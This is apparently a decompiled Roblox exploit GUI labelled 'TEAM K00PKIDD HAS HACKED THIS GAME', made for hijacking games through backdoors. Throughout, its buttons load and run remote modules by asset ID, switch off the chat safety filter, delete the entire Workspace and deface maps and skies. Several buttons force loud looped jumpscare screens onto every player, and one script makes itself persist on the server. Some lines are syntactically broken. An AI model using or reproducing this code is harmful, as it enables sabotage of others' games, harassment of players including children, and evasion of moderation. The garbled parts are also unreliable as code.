	s.SkyboxDn = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=10697352885"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Decal10 = TextLabel2:GetChildren()[34]
local Script35 = Decal10:FindFirstChild("Script")
-- PATH: Script35
task.spawn(function()
    local script = Script35
script.Parent.local function RemoteEvent_FUNC(plr)
require(10090792515).load(plr.name)
end


end)

local LocalScript6 = Decal10:FindFirstChild("LocalScript")
-- PATH: LocalScript6
task.spawn(function()
    local script = LocalScript6
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local are61 = TextLabel2:GetChildren()[35]
local Script36 = are61:FindFirstChild("Script")
-- PATH: Script36
task.spawn(function()
    local script = Script36
script.Parent.local function RemoteEvent_FUNC(plr)
require(12012115295).load(plr.name)
end


end)

local LocalScript7 = are61:FindFirstChild("LocalScript")
-- PATH: LocalScript7
task.spawn(function()
    local script = LocalScript7
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Message3 = TextLabel2:GetChildren()[36]
local Script37 = Message3:FindFirstChild("Script")
-- PATH: Script37
task.spawn(function()
    local script = Script37
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=12299781290"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://8696985260"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = true
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)

end)

local re = TextLabel2:GetChildren()[37]
local Script38 = re:FindFirstChild("Script")
-- PATH: Script38
task.spawn(function()
    local script = Script38
script.Parent.MouseButton1Down:Connect(function()
	local plr = script.Parent.Parent.Parent.Parent.Parent
	plr:LoadCharacter()
end)

end)

local Humus1 = TextLabel2:GetChildren()[38]
local Script39 = Humus1:FindFirstChild("Script")
-- PATH: Script39
task.spawn(function()
    local script = Script39
script.Parent.MouseButton1Down:Connect(function()
	for i,v in pairs(workspace:GetDescendants()) do
		if v:IsA("Sound") then
			v:Destroy()
		end
	end
end)

end)

local Hint6 = TextLabel2:GetChildren()[39]
local Script40 = Hint6:FindFirstChild("Script")
-- PATH: Script40
task.spawn(function()
    local script = Script40
script.Parent.local function RemoteEvent_FUNC(plr)
gui1=Instance.new("BillboardGui")
	gui1.Parent = plr.Character.Head
	gui1.Adornee = plr.Character.Head
	gui1.Size=UDim2.new(2.5,0,2.5,0)
	gui1.StudsOffset=Vector3.new(0,0.2,0)
	gui1.AlwaysOnTop = true
	text1=Instance.new("ImageLabel")
	text1.Image = "http://www.roblox.com/asset/?id=45120559"
	text1.Size=UDim2.new(1,0,1,0)
	text1.Position=UDim2.new(0,0,0,0)
	text1.BackgroundTransparency = 1
	text1.Parent=gui1
	plr.Character.Head.Transparency = 1
end


end)

local are62 = TextLabel2:GetChildren()[40]
local Script41 = are62:FindFirstChild("Script")
-- PATH: Script41
task.spawn(function()
    local script = Script41
script.Parent.MouseButton1Click:Connect(function()
	s = Instance.new("Sound", game.Workspace)
	Instance.new("DistortionSoundEffect", s).Level = 1
	s.SoundId = "rbxassetid://1847157122"
	s.Looped = true
	s:Play()
end)


end)

local sky2 = TextLabel2:GetChildren()[41]
local Script42 = sky2:FindFirstChild("Script")
-- PATH: Script42
task.spawn(function()
    local script = Script42
script.Parent.MouseButton1Click:Connect(function()
	s = Instance.new("Sky",game.Lighting)
	s.SkyboxBk,s.SkyboxDn,s.SkyboxFt,s.SkyboxLf,s.SkyboxRt,s.SkyboxUp = "rbxassetid://12331023197","rbxassetid://12331023197","rbxassetid://12331023197","rbxassetid://12331023197","rbxassetid://12331023197","rbxassetid://12331023197"
	s.CelestialBodiesShown = false
end)


end)

local Hint7 = TextLabel2:GetChildren()[42]
local Script43 = Hint7:FindFirstChild("Script")
-- PATH: Script43
task.spawn(function()
    local script = Script43
script.Parent.RemoteEvent.OnClientEvent:connect(function(player)
	require(12069368060).k00p(player.Name)
end)

end)

local LocalScript8 = Hint7:FindFirstChild("LocalScript")
-- PATH: LocalScript8
task.spawn(function()
    local script = LocalScript8
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local sky3 = TextLabel2:GetChildren()[43]
local Script44 = sky3:FindFirstChild("Script")
-- PATH: Script44
task.spawn(function()
    local script = Script44
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=11426185601"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint8 = TextLabel2:GetChildren()[44]
local Script45 = Hint8:FindFirstChild("Script")
-- PATH: Script45
task.spawn(function()
    local script = Script45
function click()
	imageOne = "http://www.roblox.com/asset/?id=169585459"
	imageTwo = "http://www.roblox.com/asset/?id=169585475"
	imageThree = "http://www.roblox.com/asset/?id=169585485"
	imageFour = "http://www.roblox.com/asset/?id=169585502"
	imageFive = "http://www.roblox.com/asset/?id=169585515"
	imageSix = "http://www.roblox.com/asset/?id=169585502"
	imageSeven = "http://www.roblox.com/asset/?id=169585485"
	imageEight = "http://www.roblox.com/asset/?id=169585475"

	Spooky = Instance.new("Sound", workspace)
	Spooky.Name = "Spooky"
	Spooky.SoundId = "rbxassetid://174270407"
	Spooky.Volume = 15
	Spooky.Looped = true
	Spooky:Play()

	Sky = Instance.new("Sky", game.Lighting)
	Sky.SkyboxBk = imageOne
	Sky.SkyboxDn = imageOne
	Sky.SkyboxFt = imageOne
	Sky.SkyboxLf = imageOne
	Sky.SkyboxRt = imageOne
	Sky.SkyboxUp = imageOne


	while true do
		Sky.SkyboxBk = imageOne
		Sky.SkyboxDn = imageOne
		Sky.SkyboxFt = imageOne
		Sky.SkyboxLf = imageOne
		Sky.SkyboxRt = imageOne
		Sky.SkyboxUp = imageOne
		wait(0.15)
		Sky.SkyboxBk = imageTwo
		Sky.SkyboxDn = imageTwo
		Sky.SkyboxFt = imageTwo
		Sky.SkyboxLf = imageTwo
		Sky.SkyboxRt = imageTwo
		Sky.SkyboxUp = imageTwo
		wait(0.15)
		Sky.SkyboxBk = imageThree
		Sky.SkyboxDn = imageThree
		Sky.SkyboxFt = imageThree
		Sky.SkyboxLf = imageThree
		Sky.SkyboxRt = imageThree
		Sky.SkyboxUp = imageThree
		wait(0.15)
		Sky.SkyboxBk = imageFour
		Sky.SkyboxDn = imageFour
		Sky.SkyboxFt = imageFour
		Sky.SkyboxLf = imageFour
		Sky.SkyboxRt = imageFour
		Sky.SkyboxUp = imageFour
		wait(0.15)
		Sky.SkyboxBk = imageFive
		Sky.SkyboxDn = imageFive
		Sky.SkyboxFt = imageFive
		Sky.SkyboxLf = imageFive
		Sky.SkyboxRt = imageFive
		Sky.SkyboxUp = imageFive
		wait(0.15)
		Sky.SkyboxBk = imageSix
		Sky.SkyboxDn = imageSix
		Sky.SkyboxFt = imageSix
		Sky.SkyboxLf = imageSix
		Sky.SkyboxRt = imageSix
		Sky.SkyboxUp = imageSix
		wait(0.15)
		Sky.SkyboxBk = imageSeven
		Sky.SkyboxDn = imageSeven
		Sky.SkyboxFt = imageSeven
		Sky.SkyboxLf = imageSeven
		Sky.SkyboxRt = imageSeven
		Sky.SkyboxUp = imageSeven
		wait(0.15)
		Sky.SkyboxBk = imageEight
		Sky.SkyboxDn = imageEight
		Sky.SkyboxFt = imageEight
		Sky.SkyboxLf = imageEight
		Sky.SkyboxRt = imageEight
		Sky.SkyboxUp = imageEight
		wait(0.15)
	end
end

script.Parent.MouseButton1Down:connect(click)

end)

local Decal11 = TextLabel2:GetChildren()[45]
local Script46 = Decal11:FindFirstChild("Script")
-- PATH: Script46
task.spawn(function()
    local script = Script46
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=11379488396" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Two.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Three.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Four.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Five.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Six.Texture = "http://www.roblox.com/asset/?id=11379488396"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint9 = TextLabel2:GetChildren()[46]
local Script47 = Hint9:FindFirstChild("Script")
-- PATH: Script47
task.spawn(function()
    local script = Script47
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=11306962431"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://9069609200"
				s.Volume = 9999999999999999999999999999999999999
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Remove()

				end
			end)
		end
	end
end)

end)

local re1 = TextLabel2:GetChildren()[47]
local Script48 = re1:FindFirstChild("Script")
-- PATH: Script48
task.spawn(function()
    local script = Script48
script.Parent.local function RemoteEvent_FUNC(plr)
require(9036221508).load(plr.name)
end


end)

local LocalScript9 = re1:FindFirstChild("LocalScript")
-- PATH: LocalScript9
task.spawn(function()
    local script = LocalScript9
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local re2 = TextLabel2:GetChildren()[48]
local Script49 = re2:FindFirstChild("Script")
-- PATH: Script49
task.spawn(function()
    local script = Script49
script.Parent.local function RemoteEvent_FUNC(plr)
require(12313085498).pipiu(plr.Name)
end


end)

local LocalScript10 = re2:FindFirstChild("LocalScript")
-- PATH: LocalScript10
task.spawn(function()
    local script = LocalScript10
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Kickdabells2 = TextLabel2:GetChildren()[49]
local Script50 = Kickdabells2:FindFirstChild("Script")
-- PATH: Script50
task.spawn(function()
    local script = Script50
script.Parent.MouseButton1Down:Connect(function()
	local chatservice = require(game.ServerScriptService.ChatServiceRunner.ChatService);chatservice.InternalApplyRobloxFilterNewAPI=function(self,sp,mes,textfilcon) return true,false,mes end;chatservice.InternalApplyRobloxFilter=function(self,sp,mes,toname) return mes end
end)

end)

local LocalScript11 = Kickdabells2:FindFirstChild("LocalScript")
-- PATH: LocalScript11
task.spawn(function()
    local script = LocalScript11
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Hint10 = TextLabel2:GetChildren()[50]
local Script51 = Hint10:FindFirstChild("Script")
-- PATH: Script51
task.spawn(function()
    local script = Script51
script.Parent.local function RemoteEvent_FUNC(plr)
require(12073682362).lol()
end

end)

local jump = Hint10:FindFirstChild("jump")
-- PATH: jump
task.spawn(function()
    local script = jump
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=12323250069"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://9069609200"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = true
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)


end)

local LocalScript12 = Hint10:FindFirstChild("LocalScript")
-- PATH: LocalScript12
task.spawn(function()
    local script = LocalScript12
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Humus2 = TextLabel2:GetChildren()[51]
local Script52 = Humus2:FindFirstChild("Script")
-- PATH: Script52
task.spawn(function()
    local script = Script52
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=7057923071" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Two.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Three.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Four.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Five.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Six.Texture = "http://www.roblox.com/asset/?id=7057923071"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local Decal12 = TextLabel2:GetChildren()[52]
local Script53 = Decal12:FindFirstChild("Script")
-- PATH: Script53
task.spawn(function()
    local script = Script53
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=9288240216"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://4481852618"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = false
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)

end)

local Message4 = TextLabel2:GetChildren()[53]
local Script54 = Message4:FindFirstChild("Script")
-- PATH: Script54
task.spawn(function()
    local script = Script54
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=9288240216" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Two.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Three.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Four.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Five.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Six.Texture = "http://www.roblox.com/asset/?id=9288240216"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local sky4 = TextLabel2:GetChildren()[54]
local Script55 = sky4:FindFirstChild("Script")
-- PATH: Script55
task.spawn(function()
    local script = Script55
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=12237664171"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Decal13 = TextLabel2:GetChildren()[55]
local Script56 = Decal13:FindFirstChild("Script")
-- PATH: Script56
task.spawn(function()
    local script = Script56
script.Parent.RemoteEvent.OnClientEvent:connect(function(player)
	require(11721506491)(player.Name)
end)

end)

local LocalScript13 = Decal13:FindFirstChild("LocalScript")
-- PATH: LocalScript13
task.spawn(function()
    local script = LocalScript13
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Kickdabells3 = TextLabel2:GetChildren()[56]
local Script57 = Kickdabells3:FindFirstChild("Script")
-- PATH: Script57
task.spawn(function()
    local script = Script57
function click()
	game.Workspace:ClearAllChildren()
end

script.Parent.MouseButton1Down:connect(click)

end)

local Kickdabells4 = TextLabel2:GetChildren()[57]
local Script58 = Kickdabells4:FindFirstChild("Script")
-- PATH: Script58
task.spawn(function()
    local script = Script58
script.Parent.local function RemoteEvent_FUNC(plr)
require(6422837518).roxploitv6(plr.Name)
end

end)

local LocalScript14 = Kickdabells4:FindFirstChild("LocalScript")
-- PATH: LocalScript14
task.spawn(function()
    local script = LocalScript14
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Humus3 = TextLabel2:GetChildren()[58]
local Script59 = Humus3:FindFirstChild("Script")
-- PATH: Script59
task.spawn(function()
    local script = Script59
script.Parent.MouseButton1Down:Connect(function()
	local w = workspace:GetDescendants()

	for i= 1,#w do
		if w[i]:isA("BasePart") then
			local fire = Instance.new("Fire", w[i])
		end
	end
end)

end)

local Hint11 = TextLabel2:GetChildren()[59]
local Script60 = Hint11:FindFirstChild("Script")
-- PATH: Script60
task.spawn(function()
    local script = Script60
script.Parent.local function RemoteEvent_FUNC(plr)
require(14085617275).ProblemUser(plr.name)
end

end)

local LocalScript15 = Hint11:FindFirstChild("LocalScript")
-- PATH: LocalScript15
task.spawn(function()
    local script = LocalScript15
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Decal14 = TextLabel2:GetChildren()[60]
local Script61 = Decal14:FindFirstChild("Script")
-- PATH: Script61
task.spawn(function()
    local script = Script61
script.Parent.local function RemoteEvent_FUNC(plr)
require(13772265165).TeamFatGUICrackedByLua(plr.name)
end

end)

local LocalScript16 = Decal14:FindFirstChild("LocalScript")
-- PATH: LocalScript16
task.spawn(function()
    local script = LocalScript16
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Decal15 = TextLabel2:GetChildren()[61]
local Script62 = Decal15:FindFirstChild("Script")
-- PATH: Script62
task.spawn(function()
    local script = Script62
script.Parent.local function RemoteEvent_FUNC(plr)
require(12621812058).yeskido(plr.name)
end

end)

local LocalScript17 = Decal15:FindFirstChild("LocalScript")
-- PATH: LocalScript17
task.spawn(function()
    local script = LocalScript17
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local re3 = TextLabel2:GetChildren()[62]
local Script63 = re3:FindFirstChild("Script")
-- PATH: Script63
task.spawn(function()
    local script = Script63
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://6070263388"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Volume		= 9999999999999
	tubers93.Pitch      = 1

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Kickdabells5 = TextLabel2:GetChildren()[63]
local Script64 = Kickdabells5:FindFirstChild("Script")
-- PATH: Script64
task.spawn(function()
    local script = Script64
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://1847661783"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 0.8
	tubers93.Volume		= 500000000

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Message5 = TextLabel2:GetChildren()[64]
local Script65 = Message5:FindFirstChild("Script")
-- PATH: Script65
task.spawn(function()
    local script = Script65
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://1846575559"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 1.1
	tubers93.Volume		= 500000000

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Hint12 = TextLabel2:GetChildren()[65]
local Script66 = Hint12:FindFirstChild("Script")
-- PATH: Script66
task.spawn(function()
    local script = Script66
script.Parent.MouseButton1Click:Connect(function()
	for i, b in pairs(game.Workspace:GetChildren()) do
		if b:IsA("Sound") then
			m=Instance.new("DistortionSoundEffect", b)
			m.Level = 1
		end
	end
end)

end)

local Message6 = TextLabel2:GetChildren()[66]
local Script67 = Message6:FindFirstChild("Script")
-- PATH: Script67
task.spawn(function()
    local script = Script67
script.Parent.MouseButton1Down:Connect(function()
	for i, b in pairs(game.Workspace:GetChildren()) do
		if b:IsA("Sound") then
			m=Instance.new("ReverbSoundEffect", b)
		end
	end
end)

end)

local Hint13 = TextLabel2:GetChildren()[67]
local Script68 = Hint13:FindFirstChild("Script")
-- PATH: Script68
task.spawn(function()
    local script = Script68
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://1841647093"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 0.7
	tubers93.Volume		= 500000000000000000000000000

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local LocalScript18 = V11:FindFirstChild("LocalScript")
-- PATH: LocalScript18
task.spawn(function()
    local script = LocalScript18
function dragify(Main)
	dragToggle = nil
	dragSpeed = 0.95 -- You can edit this.
	dragInput = nil
	dragStart = nil
	dragPos = nil

	function updateInput(input)
		Delta = input.Position - dragStart
		Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + Delta.X, startPos.Y.Scale, startPos.Y.Offset + Delta.Y)
		game:GetService("TweenService"):Create(Main, TweenInfo.new(.25), {Position = Position}):Play()
	end

	Main.InputBegan:Connect(function(input)
		if (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
			dragToggle = true
			dragStart = input.Position
			startPos = Main.Position
			input.Changed:Connect(function()
				if (input.UserInputState == Enum.UserInputState.End) then
					dragToggle = false
				end
			end)
		end
	end)

	Main.InputChanged:Connect(function(input)
		if (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
			dragInput = input
		end
	end)

	game:GetService("UserInputService").InputChanged:Connect(function(input)
		if (input == dragInput and dragToggle) then
			updateInput(input)
		end
	end)
end

dragify(script.Parent)

end)

-- PATH: zz
task.spawn(function()
    local script = zz
wait(1)
local value = Instance.new("ObjectValue",game.JointsService)
value.Value = script.Parent.Parent
value.Name = "does"
script.Parent = game.ServerScriptService
local cool = value.Value
while wait(.1) do
	if not cool:FindFirstChildOfClass("PlayerGui"):FindFirstChild("knnnn00ooop") then

		local knnnn00ooop = Instance.new("GuiMain")

		knnnn00ooop.Name = "knnnn00ooop"
		knnnn00ooop.Parent = cool:FindFirstChildOfClass("PlayerGui")
		knnnn00ooop.ResetOnSpawn = false
		local ca = script.Folder:Clone()
		for i,v in pairs(ca:GetChildren()) do
			v.Parent = knnnn00ooop
		end
	end
end
game:GetService("Players").PlayerAdded:Connect(function(plr)
	if plr == cool then
		if not plr:FindFirstChildOfClass("PlayerGui"):FindFirstChild("knnnn00ooop") then
		local knnnn00ooop = Instance.new("GuiMain")

		knnnn00ooop.Name = "knnnn00ooop"
			knnnn00ooop.Parent = plr:FindFirstChildOfClass("PlayerGui")
		knnnn00ooop.ResetOnSpawn = false
		local ca = script.Folder:Clone()
		for i,v in pairs(ca:GetChildren()) do
			v.Parent = knnnn00ooop
		end
		end	
		end
end)

end)

local are63 = TextLabel5:GetChildren()[1]
local Script69 = are63:FindFirstChild("Script")
-- PATH: Script69
task.spawn(function()
    local script = Script69
script.Parent.local function RemoteEvent_FUNC(plr)
require(3436957371):r6(plr.name)
end


end)

local LocalScript19 = are63:FindFirstChild("LocalScript")
-- PATH: LocalScript19
task.spawn(function()
    local script = LocalScript19
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Kickdabells6 = TextLabel5:GetChildren()[2]
local Script70 = Kickdabells6:FindFirstChild("Script")
-- PATH: Script70
task.spawn(function()
    local script = Script70
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://1839246711"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 0.9
	tubers93.Volume		= 100000000
	tubers93.Distortion = 1999999999

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Decal16 = TextLabel5:GetChildren()[3]
local Script71 = Decal16:FindFirstChild("Script")
-- PATH: Script71
task.spawn(function()
    local script = Script71
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=9422866248" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Two.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Three.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Four.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Five.Texture = "http://www.roblox.com/asset/?id=9422866248"
				Six.Texture = "http://www.roblox.com/asset/?id=9422866248"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local sky5 = TextLabel5:GetChildren()[4]
local Script72 = sky5:FindFirstChild("Script")
-- PATH: Script72
task.spawn(function()
    local script = Script72
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=9422866248"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=9422866248"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint14 = TextLabel5:GetChildren()[5]
local Script73 = Hint14:FindFirstChild("Script")
-- PATH: Script73
task.spawn(function()
    local script = Script73
script.Parent.MouseButton1Click:Connect(function()
	local m = Instance.new("Hint", game.workspace)
	m.Text = "TEAM K00PKIDD HAS HACKED THIS GAME. | DISC INVITE: .gg/vykYEeGDBF |"
end)

end)

local part2 = TextLabel5:GetChildren()[6]
local Script74 = part2:FindFirstChild("Script")
-- PATH: Script74
task.spawn(function()
    local script = Script74
script.Parent.MouseButton1Click:Connect(function()
	for i, v in pairs(game.Players:GetChildren()) do
		emit = Instance.new("ParticleEmitter")
		emit.Parent = v.Character.Head
		emit.Texture = "http://www.roblox.com/asset/?id=9698929683"
		emit.VelocitySpread = 100000
	end
end)

end)

local Decal17 = TextLabel5:GetChildren()[7]
local Script75 = Decal17:FindFirstChild("Script")
